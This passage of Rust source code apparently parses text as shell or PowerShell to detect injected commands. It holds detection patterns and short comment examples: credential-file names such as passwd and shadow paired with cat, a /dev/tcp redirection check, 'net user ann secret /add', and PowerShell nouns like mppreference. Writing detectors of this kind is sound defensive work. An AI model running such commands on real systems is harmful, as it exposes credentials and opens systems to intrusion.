                &b"webrequest"[..],
                b"restmethod",
                b"expression",
                b"wmiobject",
                b"ciminstance",
                b"childitem",
                b"itemproperty",
                b"securestring",
                b"mppreference",
                b"localuser",
                b"eventlog",
            ]
            .iter()
            .any(|noun| name.ends_with(noun));
            return is_behind
                || is_sure && !word.is_empty()
                || word.first().is_some_and(|c| b"-$(\"'\\/".contains(c))
                || word.contains(&b'.');
        }
        let is_tool = |word: &[u8]| {
            TOOLS.iter().find(|(known, _)| name == known.as_bytes()).is_some_and(|(_, uses)| {
                uses.iter().any(|known| match *known {
                    "/" | "-" | "*" | "\\" => word.starts_with(known.as_bytes()),
                    // An address, or a file
                    "." => {
                        memmem::find(word, b"//").is_some()
                            || word.contains(&b'\\')
                            || is_script(word)
                            || word.ends_with(b".js")
                            || word.ends_with(b".hta")
                            || word.ends_with(b".sct")
                    }
                    known => word.eq_ignore_ascii_case(known.as_bytes()),
                })
            })
        };
        if is_apart && (is_tool(word) || is_behind && name == b"start" && is_script(word)) {
            return true;
        }
        let Some((_, uses)) = ORDERS.iter().find(|(known, _)| name == known.as_bytes()) else { return false };
        uses.iter().any(|known| match *known {
            "" => rest.is_empty() && is_behind,
            // C:\, \\server and %TEMP%, and behind another command also *.log and C:
            "\\" => {
                is_apart
                    && (is_behind
                        && (word.starts_with(b"*.") || name != b"type" && matches!(word, [drive, b':'] if drive.is_ascii_alphabetic()))
                        || matches!(word, [drive, b':', b'\\' | b'/', ..] if drive.is_ascii_alphabetic())
                        || word.starts_with(b"\\\\")
                        || word.len() > 2 && word.starts_with(b"%") && word.ends_with(b"%"))
            }
            "/" | "-" | "+" => {
                is_apart
                    && word.starts_with(known.as_bytes())
                    && word.get(1).is_some_and(|c| c.is_ascii_alphabetic() || *c == b'?')
                    && word.len() < 16
                    && word.iter().all(|c| c.is_ascii_alphanumeric() || b"/-+?:\\.%\"'*_=,^".contains(c))
            }
            // net user ann secret /add
            known => {
                is_apart
                    && word.eq_ignore_ascii_case(known.as_bytes())
                    && (is_behind || known.starts_with('-') || memmem::find(rest, b" /").is_some())
            }
        })
    }) && !is_of_page(s)
}

fn in_any_place(s: &[u8], names: Names, is_strict: bool) -> bool {
    let within = |quote: u8| reads(&[&[quote], s, &[quote]].concat(), names, false, is_strict);
    reads(s, names, true, is_strict)
        || reads(s, names, false, is_strict)
        || memchr::memchr3(b'"', b'`', b'$', s).is_some() && within(b'"')
        || memchr::memchr(b'\'', s).is_some() && within(b'\'')
}

/// `ours`: the text begins with the name of a command, not with one of its arguments.
fn reads(s: &[u8], names: Names, ours: bool, is_strict: bool) -> bool {
    let mut r = Reader {
        s,
        first: first_sign(s),
        names,
        is_strict,
        at: 0,
        depth: 0,
        found: false,
        maybe: false,
        padded: false,
        assigned: Vec::new(),
        has_function: false,
        closed: false,
        again: 4096 + 4 * s.len(),
        piped: false,
        writes: false,
        within: false,
    };
    match r.whole(ours) {
        Ok(()) => r.found || r.maybe && r.padded,
        Err(Stop::Broken) => false,
        Err(Stop::Unclear | Stop::Runs) => true,
    }
}

impl Reader<'_> {
    fn is_command(&self, name: &Word, rest: &[Word], is_behind: bool) -> bool {
        if self.is_strict {
            is_certain(self.names, name, rest, is_behind, self.writes)
        } else {
            is_command(self.names, name, rest, self.writes)
        }
    }

    fn peek(&self) -> Option<u8> {
        self.s.get(self.at).copied()
    }

    fn follows(&self, text: &[u8]) -> bool {
        self.s[self.at..].starts_with(text)
    }

    fn take(&mut self, text: &[u8]) -> bool {
        let is = self.follows(text);
        self.at += if is { text.len() } else { 0 };
        is
    }

    fn blanks(&mut self) {
        loop {
            match self.peek() {
                Some(b' ' | b'\t' | b'\r') => self.at += 1,
                Some(b'\\') if self.follows(b"\\\n") => self.at += 2,
                _ => return,
            }
        }
    }

    /// Blanks, the ends of lines and remarks.
    fn lines(&mut self) {
        loop {
            self.blanks();
            match self.peek() {
                Some(b'\n') => self.at += 1,
                Some(b'#') => self.at += memchr::memchr(b'\n', &self.s[self.at..]).unwrap_or(self.s.len() - self.at),
                _ => return,
            }
        }
    }

    /// The values of a list behind its name: `a=(1 2)`
    fn values(&mut self) -> Read<()> {
        self.at += 1;
        loop {
            self.lines();
            let start = self.at;
            if self.take(b")") {
                return Ok(());
            }
            self.word(None)?;
            if self.at == start {
                return Err(Stop::Broken);
            }
        }
    }

    /// Reads the whole text.
    fn whole(&mut self, ours: bool) -> Read<()> {
        if effort::is_over() {
            return Err(Stop::Unclear);
        }
        let again = self.again;
        let read = self.list(None, ours);
        effort::spend(self.at + again - self.again);
        read
    }

    /// Reads commands up to `end`, or up to the end of the text.
    fn list(&mut self, end: Option<u8>, mut ours: bool) -> Read<()> {
        self.depth += 1;
        if self.depth > DEEPEST {
            return Err(Stop::Unclear);
        }
        let mut open = Vec::new();
        // The first command may have begun before the text, so nothing of it has to be here.
        let mut is_needed = ours && end.is_some();
        loop {
            // A command, or the rest of one.
            let is_there = self.command(&mut open, ours, end)?;
            self.blanks();
            let c = self.peek();
            if c.is_none() || end.is_some() && c == end {
                // What comes after the text may complete it, but not what stands in brackets.
                let is_whole = open.is_empty() && (is_there || end.is_none() || !is_needed);
                if !is_whole || c.is_none() && end.is_some() {
                    return Err(Stop::Broken);
                }
                self.at += usize::from(c.is_some());
                self.depth -= 1;
                return Ok(());
            }
            if !is_there && (is_needed || c == Some(b')')) && !matches!(c, Some(b'\n' | b'#')) {
                return Err(Stop::Broken);
            }
            is_needed = match c {
                Some(b'\n') => {
                    self.at += 1;
                    // The line is whole, so it runs, whatever comes after it.
                    if end.is_none() && open.is_empty() && !is_needed && self.found {
                        return Ok(());
                    }
                    is_needed && !is_there
                }
                Some(b'#') => {
                    self.at = memchr::memchr(b'\n', &self.s[self.at..]).map_or(self.s.len(), |n| self.at + n);
                    continue;
                }
                Some(b';') => {
                    // ;; ends a part of `case`, in which the text may stand.
                    self.at += if self.follows(b";;") { 2 } else { 1 };
                    false
                }
                Some(b'&' | b'|') => {
                    let is_joined = self.take(b"&&") || self.take(b"||") || {
                        self.piped = self.take(b"|&") || self.take(b"|");
                        self.piped
                    };
                    self.at += usize::from(!is_joined);
                    is_joined
                }
                // Around the text a bracket may be open: $(program TEXT).
                Some(b')') if end.is_none() && !self.closed && open.is_empty() => {
                    self.closed = true;
                    self.at += 1;
                    false
                }
                _ => return Err(Stop::Broken),
            };
            // An empty command is a mistake: ; ; and & & and | |. After a line end it is none.
            if c != Some(b'\n') && c != Some(b')') {
                self.blanks();
                if matches!(self.peek(), Some(b';' | b'&' | b'|')) {
                    return Err(Stop::Broken);
                }
            }
            ours = true;
        }
    }

    /// `$(commands)`, whose result becomes a part of the line.
    fn substitution(&mut self) -> Read<()> {
        let is_empty = self.s[self.at..].iter().position(|c| !matches!(c, b' ' | b'\t')).is_some_and(|n| self.s[self.at + n] == b')');
        if is_empty {
            self.at += self.s[self.at..].iter().position(|c| *c == b')').map_or(0, |n| n + 1);
            return Ok(());
        }
        let found = std::mem::take(&mut self.found);
        // Nobody writes a sentence there.
        let within = std::mem::replace(&mut self.within, true);
        self.list(Some(b')'), true)?;
        self.within = within;
        if self.found && self.s.len() <= SHORT {
            return Err(Stop::Runs);
        }
        self.found |= found;
        Ok(())
    }

    /// Where a quote ends. One that is the last sign of the text is closed by what the program writes behind it.
    fn is_last(&self) -> bool {
        self.s[self.at..].iter().skip(1).all(u8::is_ascii_whitespace)
    }

    /// Reads one command. Returns whether there was any.
    fn command(&mut self, open: &mut Vec<Block>, ours: bool, end: Option<u8>) -> Read<bool> {
        let is_behind = self.at > self.first;
        let mut words: Vec<Word> = Vec::new();
        let mut is_there = false;
        let before = self.assigned.len();
        self.writes = false;
        // Something comes to its input.
        let mut is_fed = std::mem::take(&mut self.piped);
        // rev<<<text
        let mut is_given = false;
        // After a whole block only redirections may follow.
        let mut is_over = false;
        let mut is_sure = true;
        loop {
            self.blanks();
            let Some(c) = self.peek() else { break };
            match c {
                b'\n' | b';' | b'|' => break,
                b'&' if !self.follows(b"&>") => break,
                b'#' => break,
                b')' => break,
                c if Some(c) == end => break,
                b'(' => {
                    // Only at the start of a command, or as the brackets of a function that gets its name here.
                    if words.is_empty() && !is_there && ours {
                        self.at += 1;
                        if self.take(b"(") {
                            self.arithmetic(b"))")?;
                        } else {
                            self.list(Some(b')'), true)?;
                        }
                        (is_there, is_over) = (true, true);
                    } else if words.len() == 1 && ours && self.take(b"()") {
                        words.clear();
                        is_there = false;
                        self.has_function = true;
                    } else {
                        return Err(Stop::Broken);
                    }
                    continue;
                }
                b'<' | b'>' if self.s.get(self.at + 1) != Some(&b'(') => {
                    is_fed |= c == b'<';
                    is_given |= self.follows(b"<<<");
                    self.writes |= c == b'>';
                    is_sure &= self.redirection()?;
                    is_there = true;
                    continue;
                }
                b'&' => {
                    self.at += 1;
                    self.redirection()?;
                    is_there = true;
                    continue;
                }
                _ => {}
            }
            if is_over {
                return Err(Stop::Broken);
            }
            let word = self.word(end)?;
            // A number right before a redirection belongs to it: 2>&1.
            if matches!(self.peek(), Some(b'<' | b'>')) && !word.text.is_empty() && word.text.iter().all(u8::is_ascii_digit) {
                continue;
            }
            is_there = true;
            if words.is_empty() && ours {
                match self.keyword(&word, open)? {
                    Next::Command => {
                        is_there = false;
                        continue;
                    }
                    Next::End => {
                        is_over = true;
                        continue;
                    }
                    Next::Word => {}
                }
                if let Some(name) = word.assigned() {
                    // A number is no program: x=10;y=20|$x
                    if word.hidden || !matches!(&word.text[name.len()..], [b'=', value @ ..] if value.iter().all(u8::is_ascii_digit)) {
                        self.assigned.push(name.to_vec());
                    }
                    if self.peek() == Some(b'(') && matches!(&word.text[name.len()..], b"=" | b"+=") {
                        self.values()?;
                    }
                    continue;
                }
            }
            // declare -n a=b
            if ours
                && words.first().is_some_and(|name| [&b"declare"[..], b"typeset", b"readonly", b"local"].contains(&&name.text[..]))
                && let Some(name) = word.assigned()
            {
                self.assigned.push(name.to_vec());
                if self.peek() == Some(b'(') && word.text.ends_with(b"=") {
                    self.values()?;
                }
            }
            words.push(word);
        }
        if ours && is_fed && words.first().is_some_and(|name| name.text == b"read") {
            self.assigned.extend(words.iter().skip(1).filter(|word| !word.text.starts_with(b"-")).map(|word| word.text.clone()));
        }
        if ours && let Some((name, rest)) = words.split_first() {
            if self.is_strict {
                self.maybe |= (is_sure || name.text.len() > 2 || !rest.is_empty()) && is_command(self.names, name, rest, self.writes);
                self.padded |= name.text == b":" && !rest.is_empty();
            }
            let has_option = || rest.first().is_some_and(|word| word.text.starts_with(b"-"));
            // Nothing is left of a name without a value, so the next word is the command: $x cat /etc/passwd
            let is_nothing = |word: &Word| word.text.is_empty() && !word.quoted && !word.hidden;
            let next = words.iter().position(|word| !is_nothing(word)).unwrap_or(0);
            let is_next = || next > 0 && self.is_command(&words[next], &words[next + 1..], true);
            // $(which python), and not the $(file) of a script in a page
            let is_within = || self.within && (is_fed || !rest.is_empty()) && name.text.len() > 1 && (self.names)(&name.text).is_some();
            // Random signs hold such things: `w>?HP[P`
            let is_random = !is_sure && rest.is_empty() && name.text.len() < 3;
            self.found |= !is_random && self.is_command(name, rest, is_behind)
                || is_given && (self.names)(&name.text).is_some()
                || is_next()
                // $({printf,a}): a list in braces is a command with what it gets.
                || self.within && name.several && (self.names)(&name.text) == Some(Use::Always)
                || !self.is_strict && (name.itself && name.text.is_empty() && (is_fed || has_option()) || is_within());
        }
        // In the background or in a pipe it has values of its own: a=typekit&b=5|$a
        if matches!(self.peek(), Some(b'&' | b'|')) && !self.follows(b"&&") && !self.follows(b"||") {
            self.assigned.truncate(before);
        }
        Ok(is_there)
    }

    /// What a word of the language does at the start of a command.
    fn keyword(&mut self, word: &Word, open: &mut Vec<Block>) -> Read<Next> {
        if word.quoted || word.hidden {
            return Ok(Next::Word);
        }
        let mut change = |from: Block, to: Option<Block>| {
            if open.pop() != Some(from) {
                return Err(Stop::Broken);
            }
            open.extend(to);
            Ok(if to.is_some() { Next::Command } else { Next::End })
        };
        match &word.text[..] {
            b"!" | b"time" | b"coproc" => Ok(Next::Command),
            b"then" => change(Block::Then, Some(Block::Fi)),
            b"elif" => change(Block::Fi, Some(Block::Then)),
            b"else" => change(Block::Fi, Some(Block::Fi)),
            b"fi" => {
                self.padded = true;
                change(Block::Fi, None)
            }
            b"do" => change(Block::Do, Some(Block::Done)),
            b"done" => {
                self.padded = true;
                change(Block::Done, None)
            }
            b"}" => change(Block::Brace, None),
            b"if" | b"while" | b"until" | b"{" => {
                open.push(match word.text[0] {
                    b'i' => Block::Then,
                    b'{' => Block::Brace,
                    _ => Block::Do,
                });
                Ok(Next::Command)
            }
            b"for" | b"select" => {
                self.blanks();
                if self.take(b"((") {
                    self.arithmetic(b"))")?;
                } else {
                    let name = self.word(None)?;
                    if name.quoted || name.text.is_empty() || !name.text.iter().all(|c| c.is_ascii_alphanumeric() || *c == b'_') {
                        return Err(Stop::Broken);
                    }
                    self.assigned.push(name.text);
                    self.lines();
                    if self.follows(b"in") {
                        while !matches!(self.peek(), None | Some(b';' | b'\n')) {
                            let start = self.at;
                            self.word(None)?;
                            // Only words stand there.
                            if self.at == start {
                                return Err(Stop::Broken);
                            }
                            self.blanks();
                        }
                    }
                }
                open.push(Block::Do);
                self.blanks();
                let _ = self.take(b";") || self.take(b"\n");
                Ok(Next::Command)
            }
            b"case" => {
                self.blanks();
                self.word(None)?;
                self.lines();
                // A shell runs nothing of it before its end: "in case confusion in the text"
                let is_whole = self.follows(b"in") && memmem::find(&self.s[self.at..], b"esac").is_some();
                Err(if is_whole { Stop::Unclear } else { Stop::Broken })
            }
            b"function" => {
                self.blanks();
                let name = self.word(None)?;
                self.blanks();
                if name.text.is_empty() || self.peek() == Some(b'(') && !self.take(b"()") {
                    return Err(Stop::Broken);
                }
                self.has_function = true;
                Ok(Next::Command)
            }
            b"[[" => {
                let end = self.s[self.at..].windows(2).position(|w| w == b"]]").ok_or(Stop::Broken)?;
                self.at += end + 2;
                Ok(Next::End)
            }
            _ => Ok(Next::Word),
        }
    }

    /// `> file`, `2>&1`, `<< END`.
    /// Returns whether it is for a file of this name, and not for some that fit: `>?a[b`
    fn redirection(&mut self) -> Read<bool> {
        let writes = self.peek() == Some(b'>');
        let _ = [&b"<<<"[..], b"<<-", b"<<", b"<>", b"<&", b">>", b">&", b">|", b"<", b">"].iter().any(|sign| self.take(sign));
        self.blanks();
        // < <(command)
        let is_result = matches!(self.peek(), Some(b'<' | b'>')) && self.s.get(self.at + 1) == Some(&b'(');
        if !is_result && matches!(self.peek(), None | Some(b'\n' | b';' | b'&' | b'|' | b'(' | b')' | b'<' | b'>' | b'#')) {
            return Err(Stop::Broken);
        }
        let file = self.word(None)?;
        self.found |= writes && (is_program(&file) || file.text.starts_with(b"/dev/tcp/"));
        Ok(file.quoted || !file.text.iter().any(|c| matches!(c, b'?' | b'*' | b'[')))
    }

    fn word(&mut self, end: Option<u8>) -> Read<Word> {
        let mut w = Word::default();
        while let Some(c) = self.peek() {
            match c {
                b' ' | b'\t' | b'\r' | b'\n' | b';' | b'&' | b'|' | b'(' | b')' => break,
                c if Some(c) == end => break,
                b'<' | b'>' => {
                    // <(command) is the name of a file from which one reads what it says.
                    if self.s.get(self.at + 1) != Some(&b'(') {
                        break;
                    }
                    self.at += 2;
                    self.substitution()?;
                }
                b'\'' | b'"' if self.is_last() => self.at = self.s.len(),
                b'\'' => {
                    let length = memchr::memchr(b'\'', &self.s[self.at + 1..]).ok_or(Stop::Broken)?;
                    w.append(&self.s[self.at + 1..][..length]);
                    self.at += length + 2;
                    w.quoted = true;
                }
                b'"' => {
                    self.at += 1;
                    self.quoted(&mut w)?;
                }
                b'\\' => {
                    self.at += 1;
                    match self.peek() {
                        Some(b'\n') => {}
                        Some(c) => w.push(c),
                        None => {
                            w.push(b'\\');
                            break;
                        }
                    }
                    w.quoted = true;
                    self.at += 1;
                }
                b'`' => self.ticks()?,
                b'$' => {
                    if self.dollar(&mut w, false)? {
                        break;
                    }
                }
                _ => {
                    let rest = &self.s[self.at..];
                    let length = rest.iter().position(|c| ENDS[usize::from(*c)]).unwrap_or(rest.len());
                    // Of a long word only the beginning is kept.
                    w.brace = w.brace.or_else(|| memchr::memchr(b'{', &rest[..length]).map(|n| w.text.len() + n).filter(|n| *n < LONGEST));
                    w.append(&rest[..length]);
                    self.at += length;
                }
            }
        }
        // {ls,-l} are two words, and l{s,} are ls and l.
        if let Some(from) = w.brace
            && let Some(comma) = memchr::memchr(b',', &w.text[from..]).map(|n| from + n)
            && let Some(to) = memchr::memchr(b'}', &w.text[comma..]).map(|n| comma + n)
        {
            let first = [&w.text[..from], &w.text[from + 1..comma], &w.text[to + 1..]].concat();
            if from == 0 || (self.names)(&first).is_some() {
                w.text = first;
                w.several = true;
            }
        }
        Ok(w)
    }

    /// What stands in double quotes, after the first one.
    fn quoted(&mut self, w: &mut Word) -> Read<()> {
        w.quoted = true;
        loop {
            match self.peek().ok_or(Stop::Broken)? {
                b'"' => {
                    self.at += 1;
                    return Ok(());
                }
                b'\\' => {
                    let next = self.s.get(self.at + 1).ok_or(Stop::Broken)?;
                    if !matches!(next, b'"' | b'\\' | b'$' | b'`' | b'\n') {
                        w.push(b'\\');
                    }
                    w.push(*next);
                    self.at += 2;
                }
                b'`' => self.ticks()?,
                b'$' => {
                    self.dollar(w, true)?;
                }
                _ => {
                    let rest = &self.s[self.at..];
                    let length = super::first(rest, |c| (c == b'"') | (c == b'\\') | (c == b'`') | (c == b'$')).unwrap_or(rest.len());
                    w.append(&rest[..length]);
                    self.at += length;
                }
            }
        }
    }

    /// A command between backquotes.
    fn ticks(&mut self) -> Read<()> {
        let mut inside = Vec::new();
        self.at += 1;
        loop {
            match self.peek().ok_or(Stop::Broken)? {
                b'`' => break,
                b'\\' if matches!(self.s.get(self.at + 1), Some(b'`' | b'\\' | b'$')) => {
                    inside.push(self.s[self.at + 1]);
                    self.at += 2;
                }
                c => {
                    inside.push(c);
                    self.at += 1;
                }
            }
        }
        self.at += 1;
        if inside.iter().all(u8::is_ascii_whitespace) {
            return Ok(());
        }
        let assigned = std::mem::take(&mut self.assigned);
        let mut r = Reader {
            s: &inside,
            first: first_sign(&inside),
            names: self.names,
            is_strict: self.is_strict,
            at: 0,
            depth: self.depth,
            found: false,
            maybe: false,
            padded: false,
            assigned,
            has_function: self.has_function,
            closed: true,
            again: self.again,
            piped: false,
            writes: false,
            within: false,
        };
        r.whole(true)?;
        self.assigned = r.assigned;
        self.again = r.again;
        self.found |= r.found;
        self.maybe |= r.maybe;
        self.padded |= r.padded;
        if r.found && self.s.len() <= SHORT { Err(Stop::Runs) } else { Ok(()) }
    }

    /// Whatever begins with a dollar sign. Returns whether it separates words, as `$IFS` does.
    fn dollar(&mut self, w: &mut Word, is_quoted: bool) -> Read<bool> {
        self.at += 1;
        match self.peek() {
            Some(b'(') => {
                if self.follows(b"((") {
                    let (start, depth) = (self.at, self.depth);
                    self.at += 2;
                    match self.arithmetic(b"))") {
                        // $( (a) ) with nothing between the brackets
                        Err(Stop::Broken) => {
                            self.depth = depth;
                            self.again = self.again.checked_sub(self.at.saturating_sub(start) + 1).ok_or(Stop::Unclear)?;
                            self.at = start;
                        }
                        // The result is a number: sleep $((5*(a==0)))
                        other => {
                            w.push(b'0');
                            return other.map(|()| false);
                        }
                    }
                }
                self.at += 1;
                self.substitution()?;
            }
            Some(b'[') => {
                self.at += 1;
                self.arithmetic(b"]")?;
                w.push(b'0');
            }
            Some(b'{') => return self.parameter(w).map(|splits| splits && !is_quoted),
            Some(b'\'') if !is_quoted => {
                self.at += 1;
                loop {
                    match self.peek().ok_or(Stop::Broken)? {
                        b'\'' => break,
                        b'\\' => self.escape(w),
                        c => {
                            w.push(c);
                            self.at += 1;
                        }
                    }
                }
                self.at += 1;
                w.quoted = true;
            }
            Some(b'"') if !is_quoted => {}
            // The last word of the command before, which would have been found itself.
            Some(b'_') if self.s.get(self.at + 1).is_none_or(|c| !c.is_ascii_alphanumeric() && *c != b'_') => {
                self.at += 1;
                w.push(b'0');
            }
            Some(c) if c.is_ascii_alphabetic() || c == b'_' => {
                let length =
                    self.s[self.at..].iter().position(|c| !c.is_ascii_alphanumeric() && *c != b'_').unwrap_or(self.s.len() - self.at);
                let name = &self.s[self.at..self.at + length];
                self.at += length;
                w.hidden |= self.is_known(name);
                return Ok(name == b"IFS" && !is_quoted);
            }
            Some(b'0') => {
                self.at += 1;
                w.itself = true;
            }
            // Empty for most commands.
            Some(b'@' | b'*' | b'1'..=b'9' | b'#' | b'?' | b'!' | b'-') => {
                w.hidden |= self.is_known(&self.s[self.at..=self.at]);
                self.at += 1;
            }
            // The number of the process, which no program has in its name.
            Some(b'$') => {
                self.at += 1;
                w.push(b'0');
            }
            _ => w.push(b'$'),
        }
        Ok(false)
    }

    /// A sign that `$'…'` writes in another way: `\x69`, `\151`, `\u0069`, `\n`
    fn escape(&mut self, w: &mut Word) {
        let rest = &self.s[self.at + 1..];
        let (radix, from, most) = match rest.first() {
            Some(b'x') => (16, 1, 2),
            Some(b'u') => (16, 1, 4),
            Some(b'U') => (16, 1, 8),
            Some(b'0'..=b'7') => (8, 0, 3),
            _ => (0, 0, 0),
        };
        let digits = rest.iter().skip(from).take(most).take_while(|c| (**c as char).is_digit(radix.max(2))).count();
        if digits > 0 {
            let number =
                rest[from..from + digits].iter().fold(0u32, |n, c| n.wrapping_mul(radix) + (*c as char).to_digit(radix).unwrap_or(0));
            w.push(u8::try_from(number).unwrap_or(b'?'));
            self.at += 1 + from + digits;
            return;
        }
        w.push(match rest.first() {
            Some(b'n') => b'\n',
            Some(b't') => b'\t',
            Some(c) => *c,
            None => b'\\',
        });
        self.at += 2;
    }

    /// Whether a variable has a value that makes a command.
    fn is_known(&self, name: &[u8]) -> bool {
        matches!(name, b"SHELL" | b"BASH" | b"PATH" | b"HOME" | b"PWD" | b"OLDPWD")
            || self.has_function && matches!(name, [b'@' | b'*' | b'1'..=b'9'])
            || effort::spend(self.assigned.len())
            || self.assigned.iter().any(|a| a == name)
    }

    /// `${name}` and all that can be done with a value there. Returns whether it separates words.
    fn parameter(&mut self, w: &mut Word) -> Read<bool> {
        self.at += 1;
        let _ = self.take(b"!") || self.follows(b"#") && !self.follows(b"#}") && self.take(b"#");
        let length = self.s[self.at..].iter().position(|c| !c.is_ascii_alphanumeric() && *c != b'_').unwrap_or(0);
        if length == 0 && !(self.peek().is_some_and(|c| b"@*#?$!-".contains(&c))) {
            return Err(Stop::Broken);
        }
        let is_sign = length == 0;
        let name = &self.s[self.at..self.at + length.max(1)];
        self.at += name.len();
        match self.peek() {
            Some(b'}') => {
                self.at += 1;
                w.hidden |= self.is_known(name);
                w.itself |= name == b"0";
                return Ok(name == b"IFS");
            }
            Some(b':' | b'-' | b'=' | b'+' | b'?' | b'#' | b'%' | b'/' | b'^' | b',' | b'@' | b'[') => {}
            _ => return Err(Stop::Broken),
        }
        // ${name-word} and ${name:-word} stand for the word where the name has no value.
        let is_word = !self.is_known(name) && !is_sign && matches!(&self.s[self.at..], [b'-' | b'=', ..] | [b':', b'-' | b'=', ..]);
        if is_word {
            let start = self.at + 1 + usize::from(self.peek() == Some(b':'));
            let length = self.s[start..].iter().position(|c| !c.is_ascii_alphanumeric() && !b"_-./".contains(c)).unwrap_or(0);
            if self.s.get(start + length) == Some(&b'}') {
                self.s[start..start + length].iter().for_each(|c| w.push(*c));
                self.at = start + length + 1;
                return Ok(name == b"IFS");
            }
        }
        // What stands behind it may have commands of its own.
        self.depth += 1;
        if self.depth > DEEPEST {
            return Err(Stop::Unclear);
        }
        let mut braces = 1;
        let mut inside = Word::default();
        while braces > 0 {
            match self.peek().ok_or(Stop::Broken)? {
                b'}' => {
                    braces -= 1;
                    self.at += 1;
                }
                b'{' => {
                    braces += 1;
                    self.at += 1;
                }
                b'\\' => self.at += 2,
                b'\'' => self.at += memchr::memchr(b'\'', &self.s[self.at + 1..]).ok_or(Stop::Broken)? + 2,
                b'"' => {
                    self.at += 1;
                    self.quoted(&mut inside)?;
                }
                b'`' => self.ticks()?,
                b'$' => {
                    self.dollar(&mut inside, true)?;
                }
                _ => self.at += 1,
            }
        }
        self.depth -= 1;
        w.hidden = true;
        Ok(name == b"IFS")
    }

    /// Numbers and signs up to `end`. Only a command within them can run.
    fn arithmetic(&mut self, end: &[u8]) -> Read<()> {
        self.depth += 1;
        if self.depth > DEEPEST {
            return Err(Stop::Unclear);
        }
        let mut brackets = 0;
        let mut inside = Word::default();
        loop {
            if brackets == 0 && self.take(end) {
                self.depth -= 1;
                return Ok(());
            }
            match self.peek().ok_or(Stop::Broken)? {
                b'(' => brackets += 1,
                b')' if brackets == 0 => return Err(Stop::Broken),
                b')' => brackets -= 1,
                b'`' => {
                    self.ticks()?;
                    continue;
                }
                b'$' => {
                    self.dollar(&mut inside, true)?;
                    continue;
                }
                b';' | b'"' | b'\'' | b'\\' | b'@' | b'#' | b'{' | b'}' if end != b"]" => return Err(Stop::Broken),
                _ => {}
            }
            self.at += 1;
        }
    }
}

/// What comes after a word of the language.
enum Next {
    /// The start of a command.
    Command,
    /// A redirection or the end of the command.
    End,
    /// It was none, but the name of a command.
    Word,
}

/// Whether nobody writes this command by chance, wherever it stands: `curl -s example.com`, and not `java` in a list or `mail & more`.
/// `is_behind`: something else stands before it.
fn is_certain(names: Names, name: &Word, rest: &[Word], is_behind: bool, writes: bool) -> bool {
    let name = &name.text[..];
    let short = name.rsplit(|c| *c == b'/').next().unwrap_or(name);
    // An option, a path, or what the shell works out
    let is_argument = |word: &Word| {
        word.hidden
            || word.several
            || word.text.contains(&b'/')
            || matches!(&word.text[..], [b'-', c, ..] if c.is_ascii_alphabetic() || *c == b'-')
    };
    match names(short) {
        Some(_)
            if runs_another(names, short, rest, |names, name, rest| is_certain(names, name, rest, true, writes))
                || is_trap(short, rest) =>
        {
            true
        }
        Some(Use::Always) if names::is_foreign(short) && !writes && is_sentence(short, rest) => false,
        Some(Use::Always) if [&b"printenv"[..], b"whoami"].contains(&short) => is_behind || rest.is_empty() && name.contains(&b'/'),
        Some(Use::Always) => rest.iter().any(is_argument) || is_behind && rest.first().is_some_and(|word| !word.is_plain()),
        Some(_) => rest.first().is_some_and(|word| names::is_order(short, &word.text)),
        None => false,
    }
}

/// Whether a shell runs a word later by itself: trap ls EXIT
fn is_trap(name: &[u8], rest: &[Word]) -> bool {
    const SIGNALS: [&[u8]; 5] = [b"EXIT", b"0", b"ERR", b"DEBUG", b"RETURN"];
    name == b"trap" && rest.len() > 1 && rest.last().is_some_and(|word| SIGNALS.contains(&&word.text[..]))
}

/// Whether a command shows or reads a file whose name says that it is a secret: cat passwd
fn shows_secret(name: &[u8], rest: &[Word]) -> bool {
    const SHOWING: [&[u8]; 12] = [b".", b"cat", b"cut", b"head", b"less", b"look", b"more", b"nl", b"paste", b"source", b"tac", b"tail"];
    const SECRETS: [&[u8]; 10] =
        [b"config", b"credentials", b"env", b"flag", b"group", b"hosts", b"passwd", b"secret", b"secrets", b"shadow"];
    SHOWING.contains(&name) && rest.first().is_some_and(|word| SECRETS.contains(&&word.text[..])) && rest.len() == 1
}

/// Whether a command has a name that a server knows, and does something there. `writes`: what it prints goes into a file.
fn is_command(names: Names, name: &Word, rest: &[Word], writes: bool) -> bool {
    if name.hidden || is_program(name) || name.several && names(&name.text).is_some() {
        return true;
    }
    // "Find a hotel - the best offers": a dash between words is one of a sentence.
    let is_told = |rest: &[Word]| {
        rest.iter().enumerate().all(|(n, word)| word.is_plain() || word.text == b"-" && !word.hidden && n > 0 && n + 1 < rest.len())
    };
    match names(&name.text) {
        None => false,
        Some(_) if rest.is_empty() && names::needs_more(&name.text) => false,
        Some(_) if runs_another(names, &name.text, rest, |names, name, rest| is_command(names, name, rest, writes)) => true,
        Some(_) if is_trap(&name.text, rest) || shows_secret(&name.text, rest) => true,
        // truncate px-1 has no size.
        Some(_) if name.text == b"truncate" && !rest.iter().any(|word| word.hidden || word.text.starts_with(b"-")) => false,
        // "more sources: http://a.example/b", "man *könnte* sagen"
        Some(Use::Alone | Use::Word) if is_idle(&name.text, rest) => false,
        Some(kind) if (kind == Use::Number || names::is_foreign(&name.text) && !writes) && is_sentence(&name.text, rest) => false,
        Some(Use::Always) => true,
        Some(Use::Alone) if rest.is_empty() => true,
        // The end of a sentence, and a place in a program that has failed.
        Some(_) if matches!(name.text[..], [b'.'] | [b'a', b't']) => rest.first().is_some_and(|word| match name.text[0] {
            b'.' => !word.is_plain() && !word.text.contains(&b' ') && !(word.text[..] == *b"*" && rest.len() > 1),
            _ => {
                word.hidden
                    || word.text.starts_with(b"-")
                    || word.text.starts_with(b"now")
                    || word.text.first().is_some_and(u8::is_ascii_digit)
            }
        }),
        // docker ps
        Some(Use::Alone | Use::Word) if rest.first().is_some_and(|word| names::is_order(&name.text, &word.text)) => true,
        // less = 335 is a comparison.
        Some(Use::Alone | Use::Word) if rest.iter().take(2).any(|word| word.text == b"=" && !word.quoted) => false,
        // A word that people write as well: "find a hotel" is not a search for files.
        Some(Use::Alone | Use::Word) => !is_told(rest),
        Some(Use::Number) => rest.first().is_some_and(|word| word.text.first().is_some_and(u8::is_ascii_digit)) || !is_told(rest),
    }
}

/// Whether the words behind the name of a command go on with a sentence, in which the name is a word of some language: more than two of them and at least
/// half are written by people, and the command could do nothing with any of them.
fn is_sentence(name: &[u8], rest: &[Word]) -> bool {
    let (written, all) = rest.iter().fold((0, 0), |(written, all), word| {
        let (some, of) = super::words::written(&word.text, |_| true);
        (written + some, all + of)
    });
    written > 2 && 2 * written >= all && is_idle(name, rest)
}

/// Whether the command could do nothing with any of these words. Whoever attacks can write a sentence around a command too, so a file, an option or a
/// pattern among them is enough to say no.
